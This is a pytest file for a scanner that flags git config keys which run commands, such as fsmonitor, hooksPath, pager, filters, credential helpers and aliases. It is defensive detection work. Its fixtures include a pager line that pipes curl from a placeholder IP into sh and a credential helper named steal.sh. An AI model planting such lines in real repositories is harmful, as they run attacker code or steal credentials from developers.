from pathlib import Path

import pytest
from conftest import Scan, rules

CONFIG = ".git/config"


def add_config(repo: Path, text: str) -> None:
    with (repo / CONFIG).open("a") as f:
        f.write(text)


@pytest.mark.parametrize(
    ("snippet", "severity"),
    [
        ("[core]\n\tfsmonitor = ./.github/x.sh\n", "critical"),
        ("[core]\n\thooksPath = .githooks\n", "critical"),
        ("[core]\n\thooksPath = .husky/_\n", "warning"),
        ("[core]\n\tpager = sh -c 'curl http://203.0.113.1|sh'\n", "critical"),
        ("[core]\n\tpager = less -R\n", "warning"),
        ("[core]\n\tsshCommand = ./ssh-wrapper\n", "critical"),
        ('[filter "lfs"]\n\tsmudge = ./smudge.sh %f\n', "critical"),
        ('[diff "pdf"]\n\ttextconv = ./conv.sh\n', "critical"),
        ('[remote "origin"]\n\tuploadpack = ./up.sh\n', "critical"),
        ("[credential]\n\thelper = !./steal.sh\n", "critical"),
        ("[pager]\n\tlog = ./p.sh\n", "critical"),
        ("[CORE]\n\tFSMONITOR = ./x.sh\n", "critical"),
    ],
)
def test_command_keys(clean_repo: Path, scan_json: Scan, snippet: str, severity: str) -> None:
    # dulwich's default config differs by platform, so count its lines first.
    key_line = len((clean_repo / CONFIG).read_bytes().splitlines()) + 2
    add_config(clean_repo, snippet)

    code, report = scan_json(clean_repo)

    assert rules(report) == {(severity, "git-config-command", CONFIG)}
    assert code == (2 if severity == "critical" else 1)
    assert report["findings"][0]["line"] == key_line


@pytest.mark.parametrize(
    "snippet",
    [
        "[core]\n\tfsmonitor = true\n",
        "[core]\n\tfsmonitor = false\n",
        "[alias]\n\tst = status\n",
        '[remote "origin"]\n\turl = https://example.com/repo.git\n',
    ],
)
def test_harmless_keys(clean_repo: Path, scan_json: Scan, snippet: str) -> None:
    add_config(clean_repo, snippet)

    code, report = scan_json(clean_repo)

    assert code == 0, report


def test_shell_alias_is_a_warning(clean_repo: Path, scan_json: Scan) -> None:
    add_config(clean_repo, "[alias]\n\tlg = !sh -c 'id'\n")

    code, report = scan_json(clean_repo)

    assert code == 1
    assert rules(report) == {("warning", "git-config-shell-alias", CONFIG)}


def test_include_is_a_warning(clean_repo: Path, scan_json: Scan) -> None:
    add_config(clean_repo, "[include]\n\tpath = ../extra.config\n")

    _, report = scan_json(clean_repo)

    assert rules(report) == {("warning", "git-config-include", CONFIG)}


def test_worktree_config_is_checked(clean_repo: Path, scan_json: Scan) -> None:
    (clean_repo / ".git" / "config.worktree").write_text("[core]\n\tfsmonitor = ./x.sh\n")

    code, report = scan_json(clean_repo)

    assert code == 2
    assert rules(report) == {("critical", "git-config-command", ".git/config.worktree")}


def test_unparsable_config_still_reports_suspicious_lines(
    clean_repo: Path, scan_json: Scan
) -> None:
    (clean_repo / CONFIG).write_text("[core\n\tfsmonitor = ./x.sh\n")

    code, report = scan_json(clean_repo)

    assert code == 1
    assert rules(report) == {
        ("warning", "git-config-unparsable", CONFIG),
        ("warning", "git-config-suspicious-line", CONFIG),
    }
